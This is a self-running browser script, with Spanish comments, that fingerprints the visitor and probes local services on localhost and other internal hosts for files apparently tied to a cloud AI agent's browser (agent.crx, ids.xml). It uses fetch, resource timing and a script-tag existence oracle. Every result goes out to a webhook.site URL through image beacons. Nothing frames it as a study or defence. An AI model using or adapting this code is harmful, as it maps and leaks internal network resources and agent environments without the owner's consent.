const W = 'https://webhook.site/0e58a0c0-3c0b-43a6-8570-b9f3610729c5';
const logEl = document.getElementById('log');
let seq = 0;
const now = () => Date.now();
const L = (...a) => { logEl.textContent += a.map(x => typeof x === 'string' ? x : JSON.stringify(x)).join(' ') + '\n'; };

function q(path, params) {
  try {
    const parts = Object.entries(params).map(([k, v]) => k + '=' + encodeURIComponent(String(v).slice(0, 600))).join('&');
    (new Image()).src = W + path + '?p=' + (seq++) + '&' + parts;
  } catch (e) {}
}

async function probe(f) {
  const url = 'http://localhost:31460' + f;
  const row = { f };
  // CORS (para ver status/largo) - en este server falla
  try {
    const r = await fetch(url, { mode: 'cors', cache: 'no-store', signal: AbortSignal.timeout(5000) });
    row.cs = r.status; row.ct = r.type; row.cl = (await r.text()).length;
  } catch (e) { row.ce = String(e && e.message || e); }
  // no-cors (opaque) + metadatos
  try {
    const r = await fetch(url, { mode: 'no-cors', cache: 'no-store', signal: AbortSignal.timeout(5000) });
    row.nt = r.type; row.nu = r.url; row.rd = r.redirected ? 1 : 0;
    try { const b = await r.blob(); row.bs = b.size; } catch (e2) { row.be = String(e2 && e2.message || e2); }
  } catch (e) { row.ne = String(e && e.message || e); }
  // timing de recursos (si hay Timing-Allow-Origin verás ts/ds)
  const pe = performance.getEntriesByName(url);
  if (pe[0]) { row.ts = pe[0].transferSize; row.ds = pe[0].decodedBodySize; row.ms = Math.round(pe[0].duration); }
  // oráculo de existencia por <script> (onload=200, onerror=404/otro)
  await new Promise(res => {
    const s = document.createElement('script');
    s.onload = () => { row.sl = 1; res(); };
    s.onerror = () => { row.sl = 0; res(); };
    s.src = url + (url.includes('?') ? '&' : '?') + 'x=' + now();
    document.head.appendChild(s);
    setTimeout(() => { if (row.sl === undefined) { row.sl = -1; res(); } }, 3000);
  });
  return row;
}

async function run() {
  logEl.textContent = ''; seq = 0;
  const info = {
    href: location.href, ua: navigator.userAgent, lang: navigator.language,
    tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
    scr: [screen.width, screen.height], vp: [innerWidth, innerHeight],
    t: new Date().toISOString()
  };
  q('/hello2', info); L('hello', info);
  const files = ['/', '/ids.xml', '/work-new-tab.html', '/cloud-agent-base-browser.xml?cloudComputer=true', '/agent.crx', '/robots.txt', '/favicon.ico'];
  for (const f of files) { const row = await probe(f); L('f2', row); q('/f2', row); }
  // directos (los cancelará el filtro desde página)
  for (const u of ['http://127.0.0.1:8000/', 'http://terminal.local:4173/']) {
    try { const r = await fetch(u, { mode: 'no-cors', cache: 'no-store', signal: AbortSignal.timeout(3000) });
      q('/d2', { u, t: r.type, rd: r.redirected ? 1 : 0 });
    } catch (e) { q('/d2', { u, e: String(e && e.message || e).slice(0, 120) }); }
  }
  q('/done2', { t: new Date().toISOString() }); L('DONE');
}
run();
